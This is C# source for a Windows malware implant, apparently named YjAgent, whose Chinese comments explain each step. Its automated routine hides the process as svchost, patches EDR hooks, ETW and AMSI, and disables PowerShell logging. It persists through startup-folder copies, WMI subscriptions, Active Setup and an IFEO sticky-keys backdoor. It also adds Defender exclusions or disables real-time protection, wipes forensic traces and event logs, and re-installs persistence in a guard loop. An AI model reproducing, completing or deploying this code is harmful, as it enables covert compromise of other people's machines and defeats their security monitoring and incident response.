// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        public static string Self()
        {
            if (SelfCached != null && SelfCached.Length > 0) return SelfCached;
            SelfCached = Util.SelfPath();
            return SelfCached;
        }

        // ============================================ 已落地副本台账 ==
        // 自毁时不能只靠反查注册表找副本：启动目录副本、缓存目录伪装副本、
        // AutoOps 叠加的副本都不写注册表，反查不到，结果是「自毁报告成功，
        // 但 %APPDATA% 里还躺着三个 exe」。每落地一份就登记一份。
        // 用惰性构造而不是静态字段初始化器：csc 4.0 下初始化顺序由声明顺序
        // 决定，跨文件引用容易踩到 null。
        static List<string> _landed;
        static readonly object _landedLock = new object();

        public static void MarkLanded(string path)
        {
            if (string.IsNullOrEmpty(path)) return;
            try
            {
                lock (_landedLock)
                {
                    if (_landed == null) _landed = new List<string>();
                    for (int i = 0; i < _landed.Count; i++)
                        if (string.Equals(_landed[i], path, StringComparison.OrdinalIgnoreCase)) return;
                    _landed.Add(path);
                }
            }
            catch (Exception) { }
        }

        public static List<string> Landed()
        {
            lock (_landedLock)
            {
                if (_landed == null) _landed = new List<string>();
                return new List<string>(_landed);
            }
        }

        /// <summary>扫一遍所有驻留目录，把「内容与本进程一致的副本」也算作自己的。</summary>
        // 兜底手段：万一某个副本落地时 MarkLanded 没被调到（比如由旧版本
        // 载荷写入的），这里按内容比对还能捞回来。只比对大小 + 首 512 字节，
        // 不做全文件哈希，目录里可能有大文件，全读会明显拖慢自毁。
        static void ScanResideCopies(string self, List<string> victims)
        {
            if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;
            byte[] head = null;
            long len = 0;
            try
            {
                len = new FileInfo(self).Length;
                using (FileStream fs = File.OpenRead(self))
                {
                    int n = (int)Math.Min(512, len);
                    head = new byte[n];
                    int got = 0;
                    while (got < n)
                    {
                        int r = fs.Read(head, got, n - got);
                        if (r <= 0) break;
                        got += r;
                    }
                }
            }
            catch (Exception) { return; }
            if (head == null || head.Length == 0) return;

            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            // 除了 %APPDATA% 下的 9 个驻留目录，还要扫 %LOCALAPPDATA%\Microsoft\Windows\Caches
            //，那是 AutoOps 的 masq 段落地伪装副本的地方，不在 ResideDirs 里
            // （ResideDirs 是相对 %APPDATA% 的，而 Caches 在 %LOCALAPPDATA%）。
            string[] roots = {
                root,
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)
                    + @"\Microsoft\Windows\Caches",
            };
            for (int ri = 0; ri < roots.Length; ri++)
            {
                string[] dirs;
                if (ri == 0)
                {
                    dirs = new string[ResideDirs.Length];
                    for (int i = 0; i < ResideDirs.Length; i++)
                        dirs[i] = Path.Combine(root, ResideDirs[i]);
                }
                else
                {
                    dirs = new string[] { roots[1] };
                }
                for (int i = 0; i < dirs.Length; i++)
                {
                    string dir = dirs[i];
                    string[] files;
                    try
                    {
                        if (!Directory.Exists(dir)) continue;
                        files = Directory.GetFiles(dir);
                    }
                    catch (Exception) { continue; }
                    for (int j = 0; j < files.Length; j++)
                    {
                        try
                        {
                            if (string.Equals(files[j], self, StringComparison.OrdinalIgnoreCase)) continue;
                            if (Contains(victims, files[j])) continue;
                            var fi = new FileInfo(files[j]);
                            if (fi.Length != len) continue;
                            byte[] h2 = new byte[head.Length];
                            using (FileStream fs = File.OpenRead(files[j]))
                            {
                                int got = 0;
                                while (got < h2.Length)
                                {
                                    int r = fs.Read(h2, got, h2.Length - got);
                                    if (r <= 0) break;
                                    got += r;
                                }
                                if (got < h2.Length) continue;
                            }
                            bool same = true;
                            for (int k = 0; k < head.Length; k++)
                                if (head[k] != h2[k]) { same = false; break; }
                            if (same) victims.Add(files[j]);
                        }
                        catch (Exception) { }
                    }
                }
            }
        }

        // 静默 emit：内部复用的动作（反取证 / 清痕迹 / 加排除）
        // 原本是给操作员看输出的，自动执行时没人看，直接丢弃。
        static readonly EmitFn Quiet = delegate (byte[] d, bool e, int s) { };

        // ================================================ 全自动行动引擎 ==
        // 编译期常量 Cfg.AutoOps 决定跑不跑，运行时没有开关。操作员连上之前
        // 下面这些动作已经全部完成。
        //
        // 顺序不可换：
        //   ① 进程内自保，先让自己不被看穿
        //   ② 驻留叠加，AutoReside 已写完 HKCU\Run，这里补更强的
        //   ③ 杀软对策，排除项 / 枚举 / full 级别关实时保护
        //   ④ 反取证，收尾，把前面动作留下的痕迹一起抹掉
        //
        // 全部跑在独立后台线程：任何一步卡住（PowerShell 拉起慢、Defender
        // 调用等 30 秒）都不允许拖慢上线。
        public static string AutoOpsState = "off";

        delegate string StepFn();

        static string Step(string name, StepFn fn)
        {
            try
            {
                string r = fn();
                if (r == null) r = "";
                r = r.Replace("\r\n", " / ").Replace("\n", " / ").Trim();
                if (r.Length > 200) r = r.Substring(0, 200) + "…";
                Agent.Log("autoops " + name + ": " + r);
                return r.Length == 0 ? "(空)" : r;
            }
            catch (Exception ex)
            {
                Agent.Log("autoops " + name + " FAIL: " + ex.GetType().Name + ": " + ex.Message);
                return "FAIL " + ex.GetType().Name;
            }
        }

        /// <summary>启动自动行动线程。由 Agent.Run 在 AutoReside 之后调用。</summary>
        public void AutoOps()
        {
            if (!Cfg.AutoOps) { AutoOpsState = "off"; return; }
            if (string.Equals(Cfg.AutoOpsLevel, "adaptive", StringComparison.OrdinalIgnoreCase))
            {
                AutoOpsState = "adaptive-wait";
                return;
            }
            AutoOpsState = "running";
            bool full = string.Equals(Cfg.AutoOpsLevel, "full",
                                     StringComparison.OrdinalIgnoreCase);
            // 线程名留空：Thread.Name 会出现在调试器与部分 EDR 的线程枚举里，
            // 写 "autoops" 等于自己贴一个家族标签。
            var t = Evasion.Bg(delegate () { AutoOpsBody(full); }, null);
            t.Start();
        }

        void AutoOpsBody(bool full)
        {
            var rep = new List<string>();
            int ok = 0, fail = 0;

            // 先把真实路径钉死，再干任何破坏性的事（见 SelfCached 的说明）
            string self = Self();

            // 让回连先建立：对抗动作里有几项会拉起 PowerShell，
            // 抢在握手之前跑会明显推迟上线时间。
            Thread.Sleep(1200);

            // ---------------------------------------------------- ① 自保 --
            rep.Add("unhook      " + Step("unhook", delegate () { return Evasion.UHook(); }));
            rep.Add("blockdlls   " + Step("blockdlls", delegate () { return Evasion.BDll(); }));
            rep.Add("etw         " + Step("etw", delegate () { return EvasionCred.EtwAll(); }));
            rep.Add("privs       " + Step("privs", delegate () { return EvasionCred.PrivAll(); }));

            // PEB 伪装：任务管理器 / Process Hacker / wmic 读到的都是 PEB，
            // 改完之后进程名与命令行看起来像系统服务。
            rep.Add("pebmask     " + Step("pebmask", delegate ()
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string fake = Path.Combine(sys, "svchost.exe");
                if (!File.Exists(fake)) fake = "svchost.exe";
                return EvasionCred.PebMask(fake + " -k netsvcs", fake);
            }));

            // 镜像头清零放在自保段最后：它会破坏 SelfPath 的读取能力，
            // 虽然上面已经缓存了 self，但越晚动手越少副作用。
            rep.Add("antidump    " + Step("antidump", delegate () { return Evasion.ADump(); }));

            // 从 LDR 三条链上摘掉自己 + 擦 PE 头非关键区。
            // 必须在 pebmask 之后：pebmask 要读 ProcessParameters，那条路径
            // 走的是 PEB 不是模块链，但摘完链之后 Process.MainModule 就废了，
            // 顺序反了会拿到假路径。self 已在上面钉死，这里不再依赖路径。
            rep.Add("memhide     " + Step("memhide", delegate ()
            {
                var a = new Dictionary<string, object>();
                a["action"] = "all";
                var cap = new System.Text.StringBuilder();
                MemHide.Cmd(a, delegate (byte[] d, bool eof, int st)
                {
                    if (d != null && d.Length > 0)
                        cap.Append(Encoding.UTF8.GetString(d));
                });
                return cap.ToString().Trim();
            }));

            // PowerShell 脚本块日志 / 模块日志 / 转录：全关。
            // 不开这一项，我们后面任何一次 PowerShell 调用都会被完整记录，
            // 前面做的隐藏全白费。需要管理员，普通用户返回提示。
            rep.Add("pslog       " + Step("pslog", delegate () { return EvasionForensics.Y1(false); }));

            // AMSI Provider 注销：AmsiScanBuffer 的 patch 只对「已加载 amsi.dll
            // 的本进程」有效；系统里注册的 Provider（Defender 的）还会被别的
            // 进程加载。注销 HKLM 下的 Provider 键才是全局的。
            rep.Add("amsiprov    " + Step("amsiprov", delegate () { return EvasionForensics.Y2(false); }));

            // ------------------------------------------------- ② 驻留叠加 --
            // AutoReside 已经写完 HKCU\Run 并完成迁移，这里把「不写启动项
            // 也能起来」的几条路全部铺上，互为备份，任何一条被清理工具
            // 或组策略干掉，还有别的能起。
            if (self.Length > 0)
            {
                // 启动目录副本：用户级，不需要管理员，且不在 HKCU\Run 里，
                // 启动项清理工具扫不到。
                rep.Add("startupdir  " + Step("startupdir", delegate ()
                {
                    string dir = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(dir);
                    PruneStartupCopies(dir, self);
                    string dst = Path.Combine(dir, PickResideName(dir));
                    File.Copy(self, dst, true);
                    try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                    catch (Exception) { }
                    MarkLanded(dst);   // 启动目录副本不写注册表，只能靠台账删
                    return dst;
                }));

                // WMI 永久事件订阅：不写文件、不建服务、不出现在启动项里。
                // 需要管理员，普通用户会返回「需要管理员权限」。
                rep.Add("wmipersist  " + Step("wmipersist", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["name"] = RunName;      // 与启动项同源，避免多出一个固定名字
                    a["cmd"] = self;
                    EvasionDeep.Xd("", a, Quiet);
                    return "root\\subscription -> " + self;
                }));

                // Active Setup：HKLM 登记组件，每次登录 explorer 都会执行 StubPath。
                // GUID 由 build_id 派生，不用固定值，固定 GUID 是现成 IOC。
                rep.Add("asetup      " + Step("asetup", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["guid"] = "{" + Util.MutexName() + "}";
                    a["cmd"] = self;
                    EvasionDeep.Xe("", a, Quiet);
                    return "Active Setup -> " + self;
                }));

                // IFEO 粘滞键后门：登录界面连按 5 次 Shift 即起。
                // 需要管理员；普通用户会返回「需要管理员权限」。
                rep.Add("sticky      " + Step("sticky", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["key"] = "all";
                    a["exe"] = "self";
                    EvasionDeep.Xc("", a, Quiet);
                    return Evasion.IsElv() ? "IFEO sethc/osk/utilman/magnify/narrator/displayswitch -> " + self
                                           : "需管理员，跳过";
                }));

                // 伪装副本：换个像系统缓存的名字 + 时间戳对齐 svchost.exe，
                // 与驻留副本互为掩护（两个不同目录、不同名字、同内容）。
                rep.Add("masq        " + Step("masq", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["dir"] = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.LocalApplicationData),
                        @"Microsoft\Windows\Caches");
                    EvasionDeep.Xk("", a, Quiet);
                    return "LAppData\\Microsoft\\Windows\\Caches";
                }));
            }
            else
            {
                rep.Add("persist+    (拿不到自身路径，跳过 WMI / Active Setup / IFEO / 启动目录)");
            }

            // ------------------------------------------------- ③ 杀软对策 --
            rep.Add("avscan      " + Step("avscan", delegate () { return EvasionCred.AvScan(); }));

            if (self.Length > 0)
            {
                rep.Add("exclude     " + Step("exclude", delegate ()
                {
                    var a = new Dictionary<string, object>();
                    a["action"] = "add";
                    a["path"] = self;
                    Packs.Exclude("", a, Quiet);
                    return Evasion.IsElv() ? "已加入 Defender 排除: " + self
                                           : "需管理员，跳过";
                }));
            }

            if (full)
            {
                // full 级别才关实时保护：Tamper Protection 开启时会失败，
                // 失败无害（只是这一项没生效），不影响其它动作。
                rep.Add("defender    " + Step("defender", delegate ()
                {
                    return EvasionCred.DefenderKill(false);
                }));
            }

            // --------------------------------------------------- ④ 反取证 --
            // 放在最后：它会把前面这些动作留下的 Amcache / ShimCache /
            // Prefetch / UserAssist 一并抹掉，放前面等于白做。
            // 再等一会儿，避开开机瞬间的集中文件操作（那种模式本身是行为特征）。
            Thread.Sleep(full ? 8000 : 2000);

            rep.Add("forensic    " + Step("forensic", delegate ()
            {
                return EvasionForensics.Y4("all");
            }));

            rep.Add("clean       " + Step("clean", delegate ()
            {
                var a = new Dictionary<string, object>();
                a["target"] = "all";
                EvasionDeep.Xb("", a, Quiet);
                return "prefetch / userassist / runmru / recent / pshistory / eventlog";
            }));

            // 统计口径：只有 Step 里抛异常才算失败，跳过项单独计。
            // 按整行是否包含 FAIL 判断会把 privs / forensic 这种内部子项有 FAIL、
            // 但整体跑完了的项也判成失败，非管理员环境下会报 16/18，看上去像有
            // 两个功能坏了。
            int skip = 0;
            for (int i = 0; i < rep.Count; i++)
            {
                string line = rep[i];
                // 名字段是定宽 12 列，结果从第 12 列起
                string r = line.Length > 12 ? line.Substring(12).Trim() : line.Trim();
                if (r.StartsWith("FAIL", StringComparison.OrdinalIgnoreCase)) fail++;
                else if (r.IndexOf("管理员", StringComparison.Ordinal) >= 0 &&
                         (r.IndexOf("跳过", StringComparison.Ordinal) >= 0 ||
                          r.IndexOf("需要", StringComparison.Ordinal) >= 0))
                    skip++;
                else ok++;
            }
            AutoOpsState = "done " + ok + "/" + (ok + fail) +
                           (skip > 0 ? " (" + skip + " 项需管理员已跳过)" : "") +
                           " [" + (full ? "full" : "safe") + "]";
            Agent.Log("autoops state: " + AutoOpsState);
            try
            {
                // 结果落盘一份完整版，方便事后核对（debug 关闭时不写）
                if (Cfg.Debug)
                    File.AppendAllText(Path.Combine(Path.GetTempPath(), "yj_cs.log"),
                        "===== autoops report =====\r\n" +
                        string.Join("\r\n", rep.ToArray()) + "\r\n");
            }
            catch (Exception) { }

            // ------------------------------------------------ ⑤ 常驻看护 --
            // 前面是一次性动作。真实环境里会被持续对抗：启动项被清理工具删掉、
            // 驻留副本被杀软隔离、EDR 在断线期间重新注入 hook。
            // 低频看护循环把状态补回去，断了能自己回来。
            try { GuardLoop(full); } catch (Exception) { }
        }

        /// <summary>低频自愈循环：检查驻留与 hook 状态，缺失就补回去。</summary>
        // 间隔取 150~210 秒随机：固定周期本身是行为特征（沙箱与 EDR 都
        // 会看「每 N 秒一次注册表写入」这种节律）。每轮只做读操作 +
        // 条件写，正常情况下的开销可以忽略。
        void GuardLoop(bool full)
        {
            var rnd = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            int round = 0;
            while (true)
            {
                Thread.Sleep(rnd.Next(150, 211) * 1000);
                round++;
                try
                {
                    string self = Self();
                    if (self.Length == 0) continue;

                    // ① 驻留副本还在吗？被杀软隔离 / 用户删除都会走到这里
                    if (!File.Exists(self))
                    {
                        // 自身被删了但进程还在跑，从内存镜像重新落盘做不到
                        // （.NET 拿不到自己的原始 PE），只能记录并跳过。
                        Agent.Log("guard: 自身文件已不存在 " + self);
                    }

                    // ② HKCU\Run 还指向我们吗？
                    bool haveRun = false;
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                        {
                            if (k != null)
                            {
                                string v = k.GetValue(RunName) as string;
                                if (!string.IsNullOrEmpty(v) &&
                                    string.Equals(CleanRunPath(v), self,
                                                  StringComparison.OrdinalIgnoreCase))
                                    haveRun = true;
                            }
                        }
                    }
                    catch (Exception) { }
                    if (!haveRun && File.Exists(self))
                    {
                        try
                        {
                            using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                            {
                                if (k != null) k.SetValue(RunName, "\"" + self + "\"");
                            }
                            Agent.Log("guard: 启动项被清掉，已补写 " + RunName);
                        }
                        catch (Exception) { }
                    }

                    // ③ 只读巡检，不写任何代码页，只报告。
                    //
                    // 每 4 轮（约 10 分钟）重跑 UHook + EtwAll 是自杀式的：
                    // 现场事故里目标机 01:57 上线，约 59 分钟后彻底静默，进程
                    // 再没回来。按 GuardLoop 节律第 20 轮正好落在 60 分钟，
                    // 也就是第三次重剥 ntdll。
                    // UHook 把磁盘上的干净 .text 整段盖回内存，在多线程运行中
                    // 改写正被执行的代码页，一旦与 VirtualProtect/写入撞上就抛
                    // AccessViolationException，.NET 4.0 默认不可捕获，进程当场
                    // 消失且不留日志。收益却很低：EDR 在会话运行期间重新注入
                    // hook 远少于重连时注入，而 Run() 本来就会重剥一次。
                    if (round % 4 == 0)
                        Agent.Log("guard: 存活巡检 round=" + round + "（不再热重剥 ntdll）");

                    // ④ full 级别：每 8 轮复查一次实时保护是否被系统自己恢复
                    if (full && round % 8 == 0)
                    {
                        try { EvasionCred.DefenderKill(false); } catch (Exception) { }
                    }
                }
                catch (Exception ex) { Agent.Log("guard: " + ex.GetType().Name); }
            }
    }
    }
}
